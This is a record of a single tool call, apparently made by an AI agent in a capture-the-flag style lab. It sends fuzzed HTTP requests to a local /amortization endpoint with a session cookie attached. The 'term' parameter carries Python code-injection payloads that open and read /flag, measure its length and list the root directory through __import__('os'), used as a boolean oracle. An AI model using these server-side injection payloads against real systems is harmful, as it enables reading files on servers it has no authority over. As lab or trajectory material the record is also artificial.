# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y"},"max-body-size":100,"max-requests":6,"packet":"GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n","timeout":10,"variables":{"expr":["1 if 2%3E1 else 0","1 if open(%27/flag%27).read() else 0","1 if len(open(%27/flag%27).read())%3E0 else 0","len(open(%27/flag%27).read())","1 if %27flag%27 in __import__(%27os%27).listdir(%27/%27) else 0","1 if open(%27/flag%27) else 0"]}},"identifier":"bool_oracle_probe"}
```

